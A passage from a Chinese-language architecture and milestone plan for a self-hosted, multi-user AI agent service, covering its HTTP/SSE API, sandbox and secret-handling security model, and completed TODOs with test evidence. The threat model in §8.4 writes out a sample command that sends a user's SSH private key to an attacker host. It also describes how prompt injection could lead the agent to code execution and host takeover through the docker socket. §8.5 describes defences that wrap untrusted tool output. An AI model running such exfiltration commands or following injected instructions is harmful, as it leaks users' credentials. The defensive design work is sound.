| GET | `/runs/{id}` `/runs/{id}/events?after_seq=&limit=` | trace inspector 分页读 |
| POST | `/runs/{id}/cancel` | 置 `cancel_requested`；幂等 |
| POST | `/threads/{id}/steer` | 运行中追加引导，下一个 turn 边界注入 |
| POST | `/threads/{id}/compact` | 强制压缩上下文 |
| GET | `/interrupts?status=pending` | 待办审批（前端角标） |
| POST | `/interrupts/{iid}/resolve` | `{response, scope?: once\|session}` |
| GET | `/capabilities` | **只读、用户视角**：可调用的 tools/skills/agents（名称+描述+是否需审批）；**不含**配置来源 hash、MCP command/args/env 名、hook matcher、plugin 路径 |
| GET | `/mcp/status` | **只读、已脱敏**：server 名称、连接状态、工具数、last_error（命令行与环境变量名不外泄） |
| GET | `/usage/summary` | 当前用户用量与预算余量（**无 `?user_id=` 变体**，因为没有能看别人数据的角色） |
| — | *（非 HTTP）* `python -m app.config dump\|report`、`kill -HUP <pid>`、`scripts/list_users.py` | 运维面：完整 snapshot、reload、用户与配额管理。由 shell 权限而非应用角色控制 |
| GET | `/workspaces/current` `POST /workspaces/current/reset` `GET /workspaces/current/file?path=` | 沙箱状态 + host 侧读文件（供前端渲染 diff）；reset 只清容器与临时状态，不动配置 |

SSE 细节：

- **cursor = `event_log.id`**；连接时读 `Last-Event-ID` 或 `?after=` → 先重放缺口，再进入 live fan-out（每 thread 一个 `EventHub`，多订阅者）。
- 15s `: ping` 心跳；服务端不因客户端断开而中止 run（断开 ≠ 取消，取消走 `/cancel`）。
- run 生命周期与流解耦：`POST messages` 立刻返回，允许后台跑、刷新后重新挂上流 —— 这也是 HITL 长等待的前提。
- 幂等：`client_msg_id` 唯一约束，重复提交返回同一 `run_id`。
- 响应头 `Cache-Control: no-cache`、`X-Accel-Buffering: no`（反代关闭缓冲）。

---

## 8. 安全模型

1. **认证**：`hashlib.scrypt(n, r=16, p=1, dklen=32)`，参数入库以便升级；session token `secrets.token_urlsafe(32)`，DB 存 sha256，cookie `HttpOnly; SameSite=Lax; Path=/; Secure(prod)`，滑动过期 30 天；登录限速（每 IP + 每 email）。
2. **授权**：所有 repo 查询强制带 `user_id` 谓词（`scoped_read/scoped_write` 包装，用"必须传 principal"的 API 形状防呆）。**r3 起没有 `require_admin`，也没有第二等公民端点**：唯一的权限分层是"HTTP 面（任何注册用户，只能看自己的数据与自己的能力视图）"vs"shell 面（运维：改文件、SIGHUP、CLI 脚本）"。用户之间隔离的是对话/用量/workspace，**不是能力**（能力全用户共享，ADR-015）。这条设计的可检验形式：任何返回数据的端点都不得出现别人的 id 作为查询参数 —— 除 `/capabilities` 外全部只按 principal 取数。
3. **CSRF**：非 GET 请求要求 `X-CSRF-Token` 与 cookie 中的 double-submit 值一致。**豁免 `POST /auth/login` 与 `POST /auth/register`**，否则死锁：全新浏览器无任何 cookie 时，double-submit 校验要求的 token 还没被签发过，而签发它的唯一时机（登录后）在要求它之后 → 登录页永远 403。login CSRF 危害有限（攻击者只能把受害者登进攻击者自己的账号），且 `SameSite=Lax` 已阻断跨站 POST 携带 cookie，故接受。**token 签发点**：`GET /auth/me`（前端首屏必调）与 login/register 的成功响应都会下发 `csrf_token` cookie；中间件顺序 = session 解析 → CSRF → 路由。
4. **沙箱威胁模型**：`--cap-drop ALL`、`no-new-privileges`、`--memory 2g --cpus 1 --pids-limit 256`、`--tmpfs /tmp:size=512m`、非 root `--user`、workspace 只 bind mount 该用户目录（防跨用户**文件**读）。网络按 ADR-005 三档，**缺省 `none`**（D8：容器运行期零网络 ⇒ 网关 / 同网段 / metadata / 跨用户在物理层不可达，应用层不需要再假装做过滤）。若显式放宽到另两档，**必须每用户一张独立自定义网络**，且**默认 `bridge` 禁用是硬性要求**（同网段容器互通会打破跨用户隔离）—— 两者都是 T6.4 的验收断言，不许退化。已知残余风险，全部写进文档不做过度承诺：① 共享内核（runc），不抗针对性内核提权 —— 这条 `none` 挡不住，是默认档下剩下的主要风险；② **放宽到出网模式后，沙箱可达部署环境的同网段内网设备**（路由器管理页、NAS、内网 HTTP 服务；云环境另需 route/防火墙挡 `169.254.169.254`）。缺省 `none` 正是为了把这条整体移出默认状态；要放宽就得改 `settings.yaml` + `kill -HUP`，即"每一次开网络都是一次有记录的配置变更"；③ 网络可达性 = 数据外泄通道（prompt injection 让沙箱内代码 `curl -d @~/.ssh/id_rsa attacker/`），默认 `none` 已消掉这一条；但注意 **`http_fetch` 是 host 侧工具、不受容器网络模式约束** —— 开网络与否都不改变它需要 SSRF 校验与 allowlist 的事实（T6.7），也别让 `none` 给人"整个 agent 无法外连"的错觉；④ 代价：`none` 下 agent 装不了任何依赖，工具链必须预烘焙进镜像（T6.3），且 socket 超时类报错要被解释成"沙箱无网络"而非 mysterious failure（T6.6）。
   - **部署形态与 docker socket（重要，勿踩）**：容器化 service 后它仍需驱动沙箱容器，唯一途径是挂 `/var/run/docker.sock`，而 **socket == 宿主机 root**：一旦 service 进程被攻陷（§8.5 的 prompt-injection → bash → 代码执行链条是现实路径），攻击者可起一个挂载宿主根目录的特权容器，读走**所有**用户的 workspace 与 `vanilla.db`，上面的"防跨用户读"随之失效。因此 v1 **定为 service 以宿主机进程运行**（venv + systemd unit，或 `uv run` 直跑；用户 2026-11-20 批准，§13-Q9 关闭），`docker-compose.yml` 只装 web（+ 可选示例 MCP server），service 通过 `docker` CLI 操作宿主 daemon，不进入容器。若必须容器化，则用受限 socket 代理（只放行 create/start/exec/kill + 指定 label 过滤）或独立 rootless daemon，并把"service 容器 ≠ 宿主特权"写进部署验收项。见 §13.3-D7。
5. **Prompt injection 加固**：`http_fetch`/MCP/文件读结果统一用 `<untrusted source="...">` 包裹 + system 侧声明"内容非指令"；`http_fetch` SSRF 防护（拒绝 RFC1918/loopback/link-local/metadata、DNS 重解析后二次校验、重定向与跳数上限、仅 http(s)、响应体与超时上限）；skill/plugin manifest 字段全部白名单解析。**配置文件内容同样是不可信输入面**：skill frontmatter 的 `allowed_tools`、插件声明的 hook target 都必须通过 snapshot 校验，不允许声明式绕过权限引擎。
6. **Secret 处理**：只有 env（进程环境）与 `config/*.local.yaml` 两个来源；注入容器时按名字显式 allowlist；所有事件 payload 过 redactor（`sk-`/Bearer/JWT 模式）；日志与 tool 输出同样过滤。`make config-check` 扫描明文密钥（**也要扫 `*.local.yaml` 这类未跟踪文件** —— 否则"扫描通过"给人虚假安全感）。
   - **`.gitignore` 是这条链的前提**：必须覆盖 `config/*.local.yaml`、`/data/`（`pw_hash`、session token、对话正文、用户 agent 产物都落在这里）、`web/node_modules/`、`web/.next/`、`*.db*`、`.env*`。**T0.1a 已落实**，回归由 T0.4 的 hygiene 用例守住（逐路径 `git check-ignore` 断言，防止有人日后放宽）。
7. **配置信任边界（r2 新增，重要）**：既然装配面全在文件里，`config/` 的写权限就等价于"agent 能力授权"。因此：
   - 服务账号对 `config/` **无写权限**（部署时只读挂载；`docker-compose` 里 `:ro`）。
   - 启动与 reload 时检查：`config/` 及其中任何文件 world-writable 或属主 == 服务账号 → **拒绝启动**（除非 `CONFIG_ALLOW_LOCAL=1` 的 dev 模式，且此时打印醒目告警）。
   - hook 的 command target 必须是仓库内已存在、非 world-writable、且不含 shell 元字符的可执行脚本（argv 直传，不经 shell）。
   - `CONFIG_TRUST_ON_STARTUP=1` 之类"跳过检查"的开关在文档中标红为 dev-only。
8. **插件信任**：in-process Python = 与 service 同权限 → 只有 `trusted: true`（`config/plugins.yaml` 声明、需评审）的插件可注册 callable hook / 工具。
9. **权限不可自批**：run 进程内**永不**写规则文件，`always` 档已从产品里删除；`session` 授权只进内存 TTL 表并写 `audit_log`；`once` 不留痕（除事件）。所有审批必须来自带用户身份的 resolve 请求。
10. **配额兜底（开放注册 + 全局单 key ⇒ 这一条是硬需求，不是 nice-to-have）**：
    - `per-run`：`max_turns`、wall-clock 上限、单 tool 输出字节上限。
    - `per-user`：`max_concurrent_runs`（默认 **1**）、`daily_token_budget`、注册时从 `settings.yaml` 落默认值，之后 CLI 可调。
    - **`global`：两道别人绕不过去的闸门** —— (a) `global_hourly_tokens`：账户级熔断。因为凭据只有一把（§13-D2），N 个注册用户各自不超限、加起来照样能烧穿账户；(b) `sandbox.max_live_containers`：容器数上限 + LRU 空闲回收 + 超限时 429 排队提示（不是静默丢弃）。核定原则：`max_live_containers × sandbox 单容器内存上限 ≲ 宿主可用内存的 1/3`（要给 service、web、宿主其他进程留余量）；默认取 **8**（每容器 2g ⇒ 16g），T1.5 落地时按部署环境实际资源复核并在 `config-check` 里报告越界。
11. **开放注册护栏（§13-D3 的代价，必须与注册功能同期落地）**：`POST /auth/register` 无邀请码、无首账号特权 ⇒ 攻击面从"已知用户"变成"全网"。护栏四条，缺一都不该开：(a) 注册 per-IP 限速 + per-IP 每日注册数上限（`core/ratelimit.py`，与登录桶分开）；(b) `settings.registration.open` 可一键关闭（默认 true，运维部署到公网前必须显式确认）；(c) 新账号默认 `status=active` 但预算取最保守档，异常用量（如 24h 内顶到 `daily_token_budget`）写 `audit_log` 并可在 CLI 一键 disable；(d) `/capabilities` 只回"我能用什么"，不外泄配置结构（§7）。**明确写下的残余风险**：这个服务一旦公网开放注册，实质是"任何人都能租用一台有 docker 沙箱、能出网、能花你钱的机器跑 agent"，风险接受度应由部署者决定，不是由我们的默认值替他决定 —— 所以 `registration.open` 在 `config-check` 里若为 true 且服务监听非 loopback，会打印一条 error 级提示。

---

## 9. 里程碑与 TODO

> 里程碑按序推进（M9/M10 可与 M11 交错）。每个 TODO 的"验证"是硬门槛 —— 未通过不得标记 ✅。
> 依赖：M0 → M1(配置) → M2(数据) → M3(认证) → M4(循环) → M5(流式+前端) → M6(工具+沙箱) → M7(权限) → M8(HITL) → M9(Skills) → M10(Subagents) → M11(MCP) → M12(Hooks+Plugins) → M13(硬化)

### M0 项目地基

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T0.1a | **仓库卫生 + 版本下限**（原 T0.1 的前半，已单独批准并完成）：(a) `.gitignore` 补 `config/*.local.yaml`、`/data/`、`*.db`/`*.db-shm`/`*.db-wal`、`web/node_modules/`、`web/.next/`、`web/out/`、`web/next-env.d.ts`、`*.tsbuildinfo`、`.mypy_cache/`、`.ruff_cache/`、`.env.*`。(b) 下限收紧到实际解析版本：`openai>=3.51`（原 `>=1.55`，而 ADR-001/T4.2 的 chunk/usage 归一化按 3.51 语义验证，旧版会静默产出错误 ModelEvent）、`fastapi>=0.163`、`uvicorn[standard]>=0.54` + 注释说明"下限=实际解析版本"的约定。(c) `uv lock` | ✅ 已验证：`git check-ignore -v` 对 `data/vanilla.db`、`data/artifacts/…`、`config/settings.local.yaml`、`web/node_modules/…`、`web/.next/…`、`*.db`、`.venv`、`__pycache__` 共 8 条全部命中；`git add -A --dry-run` 首次提交仅 6 文件（无 .venv/data/db）；`uv lock` 解析不变（37 包，openai 仍 3.51.0）；`uv sync` clean | ✅ |
| T0.1b | **依赖新增**：`pydantic-settings>=2.16.3`、`pyyaml>=6.0.3`、`mcp>=2.3.0`；dev 组 `ruff>=0.17.6`/`mypy>=2.4.1`/`pytest-asyncio>=1.5.0`/`pytest-cov>=7.1.0`/`jsonschema>=4.26.0`；`uv lock && uv sync`；顺带补 `pytest-asyncio` 缺失的 `asyncio_mode`/`asyncio_default_fixture_loop_scope`（不配则每次跑测试都脏一条 deprecation warning）。**原计划"不引入 cryptography"这条验证式写错了，已按实情更正**（见 ADR-007 注） | ✅ 已验证：`uv run python -c "import mcp, yaml, pydantic_settings, jsonschema"` 通过（mcp 2.3.0）；`uv run pytest -q` 退出码 **5**（tests/ 仍空，符合预期）且**输出零 warning**；`uv lock --check` 干净；包数 37→61，`fastapi 0.163.1 / starlette 1.10.0 / pydantic 2.14.3 / openai 3.51.0 / uvicorn 0.54.0 / httpx 0.28.1 / anyio 4.16.0` 全部**未被降级**（与 T0.1a 逐一比对）。**T0.1c 已撤销**：import 级守卫在 mcp 上不可执行（见 ADR-007），该传递依赖的影响可接受，不值得单列 TODO | ✅ |
| T0.2 | `app/core/env.py`：**只放部署相关** env（`DATABASE_PATH, DATA_DIR, CONFIG_DIR, REPO_ROOT, OPENAI_API_KEY, SESSION_*, ALLOW_LOCAL_SANDBOX, CONFIG_ALLOW_LOCAL, SANDBOX_IMAGE`）+ fail-fast 校验；能力参数一律走 `config/*.yaml` | ✅ 已验证：`app/core/env.py`（pydantic-settings，10 个 env 白名单 `DEPLOY_ENV_VARS`，`load_env()` 一次性收集全部错误且不回显变量值；`@lru_cache` 单例 —— env 每进程只读一次，SIGHUP reload 只换 ConfigSnapshot 不换 EnvSettings；模型 `frozen=True`，共享实例不可被消费方改写）。`pytest tests/unit/test_env.py` **37 passed**：缺 key / 空 key 报错、缓存单例与不可变性语义（成功被 memoize、失败不入缓存、显式 clear 才重读、赋值即 ValidationError）、仅给 key 时的全套默认值、`~` 展开 + 相对路径锚定 `REPO_ROOT` + `DATABASE_PATH` 跟随 `DATA_DIR`、dev-only 开关（`1/true/yes/on` 与 `0/false/no/off` 识别、垃圾值拒绝）、`SESSION_TTL_DAYS` 边界；护栏用例钉死字段白名单 = 部署面（含"无 `SESSION_SECRET`"与"能力参数不在 env"两条否定断言）。`ruff check` / `ruff format --check` / `mypy app` 全绿。**提交后评审跟进（1–4 已修，各有用例）**：① `.env` 位置改为**调用期**按运行时 `REPO_ROOT` 解析（原 import 期绑死，覆写 REPO_ROOT 会读错 dotenv）；② `REPO_ROOT` 必须绝对路径；四个路径变量拒绝"显式空值"（`VAR=` 视为笔误，走默认请 unset）；③ HOME 不可解析时 `expanduser` 的 `RuntimeError` 收进 `EnvError` 契约（systemd 无 `User=` 场景）；④ 字段默认值与 validator 的字面量收敛为共享 `DEFAULT_*` 常量。**遗留项 5**（`.env` 内未知/拼错变量静默忽略，如 `SESSION_TTL_DAY=7`）：与 `SECRET_*` 合法驻留 `.env` 的用途冲突，方向定为"不 ban 额外键、只报近似命中"，移交 T1.6。**注**：`PUBLIC_BASE_URL` 在 §11 属部署面但不在 T0.2 列表，随其消费者（M3/M5）落地时再加 | ✅ |
| T0.3 | 基础设施：`core/ids.py`(单调 UUID)、`core/clock.py`(可注入时钟)、`core/errors.py`(AppError 层级 + handler)、`core/logging.py`(结构化 JSON + request id) | ✅ 已验证：四模块落地 —— `ids.py`（**UUIDv7**/RFC 9562：48-bit ms + 同毫秒内自增 12-bit seq + 62-bit OS 随机尾；进程内单调（时钟回拨由 high-water mark 吸收、seq 溢出强制 +1ms），跨进程按时间排序，seq 起点随机化避免不同进程 id 流相邻；时间戳取自 `clock` 模块 ⇒ 测试用 `FakeClock` 精确驱动）；`clock.py`（`Clock` protocol + `SystemClock`/`FakeClock`（虚拟时间，`advance`/`sleep` 只前进不回退）+ 进程级当前钟与 `use_clock` 作用域换装；**已写明边界**：asyncio 原生定时器（`wait_for` 等）不受虚拟钟控制）；`errors.py`（`AppError` 层级，`__init_subclass__` 强制每个子类自带 `code`+`http_status`；10 类注册表被用例双向钉死；**不变量：一个 code 只映射一个 status** —— 框架校验失败因此用独立码 `validation_failed`(422)，与端点抛出的 `invalid_request`(400) 分离；`install_error_handlers` 统一 `{error:{code,message,request_id,details?}}` 信封；`RequestValidationError` 丢弃 starlette 默认体的 `input`/`ctx`（其中连**通过校验的字段值**都会回显），`msg` 过 `redact_secrets`；自定义 validator 的 msg 允许携带调用方自己提交的值 —— 约定见模块注释，validator 不得内插 secret；`RateLimitedError.retry_after_s` 非有限值（inf/NaN）归一为"无提示"（否则 `math.ceil` 在 handler 内抛 OverflowError，429 变 500），有限值同时进 `Retry-After` 头与 `details.retry_after_s`（供非 HTTP 消费方）；未知异常对外泛化 500、traceback 只进日志）；`logging.py`（单行 JSON；稳定键 ts/level/logger/msg/request_id/exception/stack；`extra` 与稳定键冲突改 `x_` 前缀 ⇒ request_id 不可被伪造；contextvar 请求关联 + **纯 ASGI** `RequestContextMiddleware`（不选 BaseHTTPMiddleware：SSE 长连接），入站 `X-Request-ID` 仅形状干净才沿用否则重铸，出站头**替换而非追加**（inner 与 handler 都可能已盖章，双值即分裂）；`configure_logging` 摘除 uvicorn 自带的 plaintext handler 并强制 propagate 进 root、仅静音 `uvicorn.access` —— 否则启动行与 traceback 会以非 JSON 行混进同一 stdout）；`redact_secrets` 覆盖 sk-/Bearer/JWT/PEM，作用于序列化后整行，公开给 T2.3 事件面复用）。`uv run pytest` **125 passed**；四个新模块 **100% statement 覆盖**；id 单调性用例含同毫秒 5000 连发（越过 seq 溢出）与回拨场景；`ruff check` / `ruff format --check` / `mypy app` 全绿。**设计要点**：Starlette 的 ServerErrorMiddleware 在请求中间件**外层** —— 500 处理器从 scope 镜像找回 request id 重新绑定（否则错误体与日志双双失去关联），并由处理器自盖 `X-Request-ID` 头（该响应不经过中间件的盖章路径），头/体在所有错误路径一致有用例钉死 | ✅ |
| T0.4 | `Makefile`：`lint`(ruff check+format --check, mypy app, config-check)、`test`、`dev`、`config-check`、`sandbox-build`、`gen-ts`。`test` 目标要能容忍"暂无测试"阶段（`pytest -q \|\| [ $$? -eq 5 ]`），但一旦 `tests/` 非空就必须以真实结果判定。**另加 `tests/unit/test_repo_hygiene.py`**：把 T0.1a 的 `.gitignore` 断言固化成用例（逐路径 `git check-ignore`，并断言 `/data`、`*.db`、`config/*.local.yaml`、`web/node_modules` 不可能被跟踪；**同时钉死 `.env.example` 可跟踪而 `.env`/`.env.local` 被忽略**——`.gitignore` 里的 `!.env.example` 反选防止将来"顺手放宽"被反向误删），防止将来有人"顺手"放宽。**T0.3 验证新增补漏**：`.gitignore` 尚不覆盖 coverage 产物（`.coverage`、`htmlcov/`、`cov.json`），跑过 `--cov` 后即成为未跟踪垃圾 —— 一并纳入 hygiene 断言 | ✅ 已验证：`Makefile` 落在**仓库根**，全部 uv 命令 `cd service` 后执行（实测在 service 外跑 pytest 会静默 rc=5"no tests collected"，这类事故只能靠入口收口防住）。后续里程碑目标带守卫而非假成功：`config-check` 在 `service/app/__main__.py` 出现前打印 SKIP 并退出 0（lint 串它 ⇒ 现在全绿、T1.6 落地当天自动成为硬门槛，无需再改 Makefile）；`gen-ts`/`sandbox-build` 在 T5.3/T6.3 落地前**如实报错退出**；`dev` 对已存在的部分自动启用（API 进程随 T5.2、前端随 T5.4 出现即纳入）。`test` 按门槛保留 rc5 容忍并已实证双向：空目录 raw rc=5 → 包装后 0；放置失败用例 → make 报 `Error 1`、退出非 0。hygiene 用例**三层**设计（单改一层骗不过另两层）：规则层 `git check-ignore --no-index`（37 个代表路径，纯规则判定、不受跟踪状态漂移影响）、状态层 `git ls-files` + `:(exclude).env.example` 反选 magic（防 `add -f` 与将来误删模板）、源码层钉 `.gitignore` 文本关键行（含 `!.env.example` 反选与 coverage 产物四条）。`.gitignore` 补 coverage 产物：`.coverage`、`.coverage.*`、`htmlcov/`、`cov.json`。门槛复跑：`make lint` 全绿（SKIP 提示可见）；故意注释 `/data/` 行 → hygiene 立即转红，还原 → 43 passed；全套 **168 passed**、ruff/format/mypy 全绿 | ✅ |
| T0.5 | `docs/architecture.md`：抽取 §3/§4/§7/§8 的稳定描述（契约、协议、不变量、配置面） | 人工评审 | ✅ 已验证（人工评审通过 2026-11-23）：`docs/architecture.md` 九节 —— 定位形态/总览图/七不变量/配置面与 SIGHUP reload/数据边界/事件+SSE+模块边界契约/API+错误信封（按 T0.3 落地事实写）/安全摘要/HITL 语义；头部写明 drift 规则（决策以 plan 为准、字段细节以代码与生成 schema 为准、本文不引入新决策）。程序化保真自检：总览图与 §3 **逐字节一致**、EventType **26 值全等**、隐私 grep 干净。README 索引经用户确认不加 | ✅ |

### M1 配置层（config-as-code，ADR-015 落地）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T1.1 | `app/config/schema.py`：`Settings/ToolConfig/PermissionsConfig/HookConfig/MCPConfig/PluginsConfig` 的 pydantic 模型（strict、`extra="forbid"`），以及共享的 skill/agent frontmatter 模型 | 单测：未知字段报错、类型/枚举校验、必填缺失报错清晰 | ✅ 已验证：`app/config/schema.py`（六文件根模型 + `SkillFrontmatter`/`AgentFrontmatter`；统一 `MODEL_CONFIG = strict + extra=forbid + frozen`——frozen 从叶子起落实不变量 6）。**实现要点**：① pydantic 2.14 实测 strict 模式拒绝 `str→StrEnum`（按身份判），YAML 来源必然给 str，故每个枚举带 `*Input` 别名（`Field(strict=False)` 注在**最内层**：字段/列表元素/dict key 三处深度各有用例钉死），错误文案保持 `Input should be 'a' or 'b'`；int→float 加宽保留（YAML `cpus: 1`），数字字符串一律拒绝。② secret 面：`provider.api_key` 与 MCP server 的 `env`/`headers` 值为 `SecretStr`（repr/`model_dump(json)` 均 `**********`，用例断言密文不出现在 repr）；`${env:}` 由 T1.2 在**校验前**展开，模型只见实值。③ 枚举即词汇表：`PermissionMode`（含 camelCase `acceptEdits`）、`PermissionEffect`（**无 `always`**，ADR-009）、`NetworkMode`（**三档可表达、默认 `bridge` 不可表达**——用例专门断言 `"bridge"` 被拒，§8.4）、`HookEvent` 12 值按 T12.1 wire 名逐个钉死、`MCPTransport{stdio,streamable_http}`（transport 字段互斥：stdio 必填 command 且禁 url/headers，http 反之）。④ **内置工具目录是闭集**：`ToolCatalog` 一工具一字段（16 名，`BUILTIN_TOOL_NAMES` 由字段表派生并被用例钉死），tools.yaml 的键拼错=extra_forbidden 而非静默忽略；`TOOL_TIMEOUT_S_HARD_MAX`/`TOOL_RESULT_BYTES_HARD_MAX` 只声明不拒绝——**超限值必须能通过校验**，T6.1 的契约是"钳制+warning"，schema 先拒绝会让那条用例无从执行。⑤ 默认值=决策的落点：`network_mode=none`（D8）、`registration.open=true`+per-IP 5/h、10/日（§8.11）、`max_concurrent_runs=1`、`max_live_containers=8`（注释写明 §8.10b 重算原则，T1.5 复核）、hook `on_timeout=block`+`timeout_ms=10_000`、MCP `requires_approval=true`（新 server 先问后动）、`permissions.allowed_modes` 缺省**不含 bypass**（T1.1 自订：与 D8"最严即默认、放宽须显式"同姿态，已在此记录供评审）。provider 三必填字段（D1）+ `allowed_models` 缺省=None→`effective_allowed_models` 解析为 `(model_name,)`、显式给出必须包含 default（单文件内交叉校验）。⑥ 边界写明不越权：路径只查形状（绝对/`..`/反斜杠拒绝，存在性与越 config/ 归 T1.2/T1.7）；pattern 语法、引用完整性（skill→tools 等）、跨文件合并全部让位 T1.4/T1.6。`tests/unit/test_config_schema.py` **128 passed**：全模型未知字段扫掠、§5 字段名白名单逐模型钉死（防无声改名漂移，手法同 test_env 的 DEPLOY_ENV_VARS）、必填 loc+"Field required" 逐字段、范围/形状表驱动（temperature/top_p/retries/timeout_ms/domain/slug/memory spec…）、决策性默认值逐条、SecretStr 不回显、frozen 端到端、两份"真实文件"整档冒烟。门槛：`app/config` **statement 覆盖 100%**；全套 **296 passed**；`ruff check`/`format --check`/`pyright` 全绿；`make lint`/`make test` 从仓库根通过；隐私 grep 干净。`app/config/__init__.py` 就位（M1 各件落点索引） |
| T1.2 | `app/config/loader.py`：读 `config/*.yaml`、`${env:VAR}` 展开（禁止 `${file:}`）、路径相对 `REPO_ROOT` 解析 + 禁止越出 `config/`、**收集式校验**（`ConfigIssue` 一次报全，不 fail-fast 于第一条） | 单测：缺 env 变量、越界路径、语法错、多问题一次性列出；fixture 目录覆盖 | ✅ 已验证：`app/config/loader.py`（`load_config_files(repo_root, config_dir, environ)` → `LoadedConfig{六模型|None, issues, sources(sha256)}`，同步纯读、绝不抛配置性异常）+ `app/config/issue.py`（`ConfigIssue` 四字段照 §4 原样；独立小模块供 loader/snapshot/config-check 无环共用，snapshot 落地时按 §4 名义再导出；`loc_to_path` 渲染 pydantic loc：`rules[1].effect`、dict-key 的 `[key]` 尾缀折叠）。**要点**：① 展开在**校验前**、单遍不回扫：`${env:NAME}` 整串/内嵌均可；`${file:}` 指名拒绝；其它 `${scheme:}`（含 `${ENV:X}` 大小写笔误）报"did you mean"；无冒号 `${HOME}` 视为普通文本（note 里可写 shell）；未设置与**设置但为空**均报错、只点名不回显值；展开失败的文件**跳过 schema 校验**（故障隔离：占位符再校验只会制造级联噪音）。② 收集式：六文件按固定序全量过一遍，一文件多错全列（errors-mixed fixture 实测 10 error + 3 warning 一次出全），顺序确定性有用例钉死；`settings.yaml` 缺失=error，其余五文件缺失=warning+**schema 默认值模型**（"文件消失"在 dump 里永远可见，ADR-015）。③ 路径面：`plugins[].path` 与 command 型 `hooks[].target` 相对 REPO_ROOT 词法解析后必须落在 config 目录内（symlink 属 T1.7 信任边界、存在性属 T1.6 —— 已写明不越权）；越界为 error 但**不**清空模型（拒绝权在 has_errors 闸门）。④ YAML 面：SafeLoader only、**重复键拒绝**（PyYAML 静默 last-wins 对权限文件是事故面；`<<` merge 保持合法且有用例）、多文档/非标量根/坏 UTF-8/目录占位各报清晰 issue、语法错带 `file:行号`（§4 source 形状）。`tests/fixtures/configs/` 六套目录（valid-minimal / valid-full / errors-mixed / bad-env / bad-syntax / bad-paths）+ tmp_path 树覆盖矩阵。门槛：新增 **30** 用例、全套 **326 passed**；`app/config` 覆盖 **99%**（仅环境相关的通用 OSError 防御分支未覆盖，225–227 行）；ruff/format/pyright 全绿；`make lint`/`make test` 通过；fixtures 隐私 grep 干净 |
| T1.3 | `app/config/snapshot.py`：`ConfigSnapshot`（version/sources sha256/合并后视图）+ `ConfigStore.swap()` 原子替换 + `RunContext.config` 引用旧快照语义 | 单测：reload 前后两个 run 各持自己快照；swap 失败保留旧快照；version 单调 | ✅ 已验证：`ConfigSnapshot` 为 frozen dataclass（version / loaded_at（取自 `core/clock`，FakeClock 精确断言）/ sources sha256 透传 / 六模型 / 存活 warnings），深不可变有端到端用例（frozen dataclass + 冻结 pydantic 模型 + tuple，三层赋值全拒）——不变量 6 的"run 持旧快照不撕裂"由**指针替换 + 对象不可变**两件事共同买到。**`ConfigStore`**：`current` 无锁读（单属性读 + 不可变对象，读到的必是完整一代）；所有写路径过 `asyncio.Lock`（`reload()` 的 I/O 也在锁内 ⇒ 两次 SIGHUP 不可能乱序发布；`swap()` 是循环线程同步方法，天然不与任何东西交错）。`swap(candidate)` = §4 语义"先构建+校验新快照，全绿才原子替换，失败保留旧的"，并强制 **version 恰好 +1**（无空洞单调序列；被拒候选不烧号，用例断言失败序列后首个成功仍是 2）。`reload()` 永不抛配置性异常（连 load 拒绝都收进 `ReloadReport{ok, previous_version, version, issues}`）；`bootstrap()` 才是 fail-fast 启动面（抛 `ConfigLoadError`，异常携带**完整诊断**=load 期 issues+validate 错——评审自纠一处：初版把 cross-file 拒绝的异常体写成了只含 warnings）。`validate()` 现在收掉两条只有装配完整视图才能回答的冲突（permissions.yaml `default_mode` ∉ settings.yaml `allowed_modes`；`disallow_bypass=true` 却仍把 bypass 留在 `allowed_modes`——policy 是硬约束、二者矛盾拒启动，错误面按 source 指回真正写错的文件）；T1.4 同名冲突、T1.6 引用完整性沿用自己的钩子长在同一方法。§4 名义归属处理：`ConfigIssue` 类对象仍住 `issue.py`，snapshot 模块 re-export（同一 class object，有 is 断言用例）。`CONFIG_PERMISSIVE=1`（§4 注）**不在本层消费**——拒启动是调用方策略，落点在 T1.8 启动接线（届时随白名单进 `core/env.py`）。`RunContext` 本体随 T4.4/T4.5 出现，届时按"构造时抓 `store.current` 引用、全程不再读 store"实现——本项已把该语义依赖的不可变性与代际隔离全部钉死。测试 18 用例（tmp 树编辑驱动真 reload）；全套 **344 passed**；`app/config` 覆盖 99%→**snapshot 100%**；ruff/format/pyright、`make lint`/`test` 全绿 |
| T1.4 | 合并规则：`plugins/<name>` 资源贡献、`*.local.yaml` 覆盖门控、permission 并集 + deny 优先 + 插件禁声明 bypass、**同名冲突报 error**（skill slug / tool name / mcp server / hook matcher） | 单测：4 类冲突各报一条 error；local 覆盖在未开开关时被忽略 | ✅ 已验证：新增 `app/config/merge.py`（`PluginContribution`/`Origin`/`MergeOutcome`/`merge_contributions`），loader 抽出单文件摄取 `_ingest_document`（roster 与 local 共用同一条 parse→expand→validate 管线）并新增 `load_local_overlays`/`OverlayBundle`。**语义落点**：① **"插件禁声明 bypass、不得覆写 policy 段"由类型执行**——`PluginContribution` 根本没有 policy/default_mode/整文件覆写字段（字段集被用例钉死），运行时审查无从谈起；permission rules 为**并集**（operator 在前、插件按 roster 序），每条规则携 `Origin{source,index}`（§4 rule_source=文件+序号、§6 `tool_call.rule_source` 的数据源）。② **四类冲突跨源报 error 且一次报全**：skill slug、tool name（builtin 名永久保留）、MCP server name、hook matcher（`(event,matcher)` 对）+ agent name 第五族；**同源内重复合法**（同文件两个 `PreToolUse/bash` 守卫是 T12.1 的正常形态）；冲突条目不并入（保持 union 可构造）但其余照常合并，全部冲突一轮报完。③ roster 门控：未注册插件的贡献 = error（"no unlisted capability"），disabled = warning + 跳过；插件 command hook target 复用 §5 词法收束（config 目录外即 error）。④ **local 覆盖 = 整文档替换、绝不做字段级深合并**（深 YAML merge 正是 ADR-015 要消灭的静默覆写面）；gate 关（缺省）时文件**被忽略但发 warning**（"ignored" 不等于 silent）、不进 sources；gate 开时 base+local 双双入 sources（审计能看到谁赢）；未知 stem（如 `setting.local.yaml` 笔误）= error；扫描序 = roster 序（sources/issues 与 base 同构、确定性有用例）。⑤ `ConfigSnapshot` 增 `rule/hook/mcp_origins` 三元组，`__post_init__` **结构性强制 1:1 对齐**（含 `dataclasses.replace` 路径，错位=构造期 ValueError）；`source_for` 改为"实际生效文档"归属（local 胜出时跨文件错误指回 local 文件而非被替换的 base）。⑥ `load_config`/`bootstrap`/`reload` 贯通 `allow_local` + `contributions` 参数（缺省保持 T1.3 行为，旧用例零改动）；接线点：`CONFIG_ALLOW_LOCAL` 已在 T0.2 白名单，T1.8 启动接线；contributions 的生产者 = T12.5 registrar。**遗留两条（写入后续 TODO）**：operator 侧 skills/agents 